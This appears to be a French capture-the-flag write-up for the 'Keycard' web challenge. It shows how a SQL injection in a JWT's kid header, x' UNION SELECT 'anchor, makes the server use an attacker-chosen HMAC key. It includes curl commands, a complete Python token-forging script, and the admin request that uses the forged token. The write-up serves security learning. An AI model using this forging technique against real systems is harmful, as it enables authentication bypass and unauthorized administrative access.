---
title: "Keycard — SQLi dans le kid JWT et bypass de signature"
category: "Web"
difficulty: "Hard"
ctf: "HackTheWeb 2026"
competition: hacktheweb-2026
date: 2026-12-05
points: 500
tags:
  - jwt
  - kid-injection
  - sql-injection
  - auth-bypass
  - webverselabs
summary: "Le kid du JWT est concaténé dans une requête SQL : une injection UNION permet de choisir la clé HMAC de vérification, donc de forger un token role:admin signé avec une valeur connue."
lang: fr
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters) — write-up individuel, joué sous le pseudo **r0r0**. Flags volontairement masqués (`WEBVERSE{REDACTED}`).*

## Briefing

> Transom Access Control gère l'accès aux bâtiments : badges, droits sur les portes, planning des entrées, depuis une console unique.

## Recon

- `/login` (operator), `/register` (auto-inscription ouverte), `/dashboard`, `/admin/door-schedule` (zone admin).
- On s'inscrit librement et on se connecte :

```bash
curl -c jar -X POST "$U/register" --data 'display=Echo Tester&username=e.tester&password=hunter2secret'
curl -c jar -X POST "$U/login"    --data 'username=e.tester&password=hunter2secret'
```

- Le login renvoie un **JWT** en cookie `kc_token` :

```
Header : {"alg":"HS256","kid":"sk-active","typ":"JWT"}
Payload: {"sub":"e.tester","role":"staff","display":"Echo Tester","badge_no":"TRN-76508",...}
```

- Avec `role:staff`, `/admin/door-schedule` renvoie **403 "Not your zone"**. Il faut `role:admin`.

## Exploitation

### Le point faible : le `kid`

Le header JWT contient `"kid":"sk-active"`. Le serveur s'en sert pour **récupérer la clé HMAC de vérification**, via une requête du type :

```sql
SELECT secret FROM signing_keys WHERE kid = '<kid>'
```

Le `kid` provient du token (contrôlé par l'attaquant) et est concaténé sans échappement → **SQL injection dans le `kid`**. En injectant un `UNION SELECT`, on **choisit nous-mêmes la clé** que le serveur utilisera, puis on signe le token avec cette même valeur.

| Vecteur | Résultat sur `/admin/door-schedule` |
|---|---|
| `alg:none` | 302 (rejeté) |
| `kid` path traversal `/dev/null` (clé vide) | 302 (rejeté) |
| **`kid` SQLi UNION** (`x' UNION SELECT 'anchor` + clé=`anchor`) | **200** |

### Forge du token

```python
import base64, hmac, hashlib, json
b64 = lambda b: base64.urlsafe_b64encode(b if isinstance(b, bytes) else b.encode()).rstrip(b'=').decode()
header  = {"alg":"HS256","kid":"x' UNION SELECT 'anchor","typ":"JWT"}
payload = {"sub":"e.tester","role":"admin","display":"Echo Tester","badge_no":"TRN-76508","iat":1796487169,"exp":1796515969}
key = "anchor"                            # == valeur injectée via UNION
h = b64(json.dumps(header,  separators=(',',':')))
p = b64(json.dumps(payload, separators=(',',':')))
sig = b64(hmac.new(key.encode(), (h+'.'+p).encode(), hashlib.sha256).digest())
print(h+'.'+p+'.'+sig)
```

Le serveur exécute `... WHERE kid = 'x' UNION SELECT 'anchor'` → la requête retourne `anchor` comme clé → la signature HMAC(`anchor`) est valide → `role:admin` accepté.

```bash
TOK=$(python3 forge.py)
curl -sk -H "Cookie: kc_token=$TOK" "$U/admin/door-schedule"
```

```html
<h1 class="main__title">Master door schedule</h1>
WEBVERSE{REDACTED}
```

## Récapitulatif

**Chaîne :** JWT `HS256` dont le `kid` est injectable en SQL → `kid = x' UNION SELECT 'anchor` fait utiliser `anchor` comme clé de signature → on forge un token `role:admin` signé avec `anchor` → accès `/admin/door-schedule` → flag.
